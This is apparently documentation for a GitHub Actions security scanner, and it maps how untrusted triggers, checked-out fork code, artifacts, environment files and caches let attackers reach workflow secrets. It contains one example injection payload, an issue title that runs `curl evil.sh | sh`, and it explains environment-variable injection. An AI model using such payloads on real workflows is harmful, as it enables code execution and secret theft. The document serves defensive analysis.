# The GitHub Actions attack surface

A workflow is a program that runs with privileges (secrets, a writable token, cloud identity) and is triggered by
events, many of which outsiders control. This note maps where attacker-controlled data enters, what it can reach,
and which actaudit rules model each path.

## 1. Entry points

| Trigger | Who can cause it | Runs with secrets? | Token |
|---------|------------------|--------------------|-------|
| `issues`, `issue_comment` | anyone with an account | yes | repository default, often write |
| `discussion`, `discussion_comment`, `gollum` | anyone (where enabled) | yes | default |
| `pull_request_target` | anyone who can open a pull request | yes | default, base repository |
| `workflow_run` | whoever triggered the upstream workflow, including fork PRs | yes | default |
| `pull_request` from a fork | anyone, subject to the fork approval policy | no | read-only |
| `push`, `workflow_dispatch`, `schedule` | people with write access | yes | default |

The dangerous combination is the first block: events an outsider can trigger that run **in the base repository's
context**. `pull_request_target` and `workflow_run` exist precisely so that untrusted contributions can be handled
with privileges (labelling, commenting, deploying previews), which is why they are the usual root of
"pwn request" incidents.

## 2. How data crosses the boundary

1. **Expression substitution.** `${{ }}` is evaluated by the runner *before* the shell sees the script, so the value
   becomes source code. An issue title of `"; curl evil.sh | sh; #` closes the quote. This is not escaping a
   string; it is writing the script ([AA001](../rules.md#aa001-template-injection)).
2. **Checked-out code.** Checking out a fork's head in a privileged workflow and then running anything that reads
   the working tree (`npm install`, `make`, `pip install .`, test runners, even git hooks) executes the attacker's
   code ([AA002](../rules.md#aa002-untrusted-checkout)).
3. **Artifacts.** A `workflow_run` job that downloads artifacts produced by a fork's run trusts files the attacker
   wrote ([AA003](../rules.md#aa003-artifact-poisoning)).
4. **Environment files.** `$GITHUB_ENV` and `$GITHUB_PATH` define state for every later step; a newline in
   untrusted text defines arbitrary variables such as `BASH_ENV` or `NODE_OPTIONS`
   ([AA004](../rules.md#aa004-env-injection)).
5. **Caches.** Cache entries written on the default branch are read by later runs, including release jobs
   ([AA014](../rules.md#aa014-cache-poisoning)).

## 3. Indirect flows

Real workflows rarely paste `github.event.issue.title` straight into a script. The value travels:

```
github.event.comment.body
  -> env.BODY                         (job env)
  -> steps.parse.outputs.cmd          (echo "cmd=$BODY" >> $GITHUB_OUTPUT)
  -> needs.parse.outputs.cmd          (job output)
  -> inputs.command                   (reusable workflow input)
  -> run: ./deploy ${{ inputs.command }}
```

Pattern matchers that only look at the last line see `inputs.command` and can't tell whether it is safe. actaudit
tracks the whole chain, across files, and reports it as the finding's threat path
([architecture](../architecture.md#the-analysis)).

## 4. What the attacker gets

Severity depends on the job the code runs in: its `GITHUB_TOKEN` permissions (push, release, merge), the secrets
it references or inherits, `id-token: write` (cloud logins through OIDC), and the runner (a persistent self-hosted
runner inside a network). actaudit reports this as the finding's **impact**, and the HTML report summarizes it
per workflow.

Even a job with no secrets and a read-only token is not harmless: code running there can write cache entries and
upload artifacts that privileged workflows later consume. That is why fork pull request flows are reported as
medium rather than ignored, and why AA014 is correlated with AA001 and AA002 findings.

## References

* GitHub Security Lab, [Keeping your GitHub Actions and workflows secure: preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
  and [untrusted input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
* GitHub Docs, [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
* Unit 42, [ArtiPACKED: hacking giants through a race condition in GitHub Actions artifacts](https://unit42.paloaltonetworks.com/github-repo-artifacts-leak-tokens/)
* Adnan Khan, [The monsters in your build cache: GitHub Actions cache poisoning](https://adnanthekhan.com/2024/05/06/the-monsters-in-your-build-cache-github-actions-cache-poisoning/)
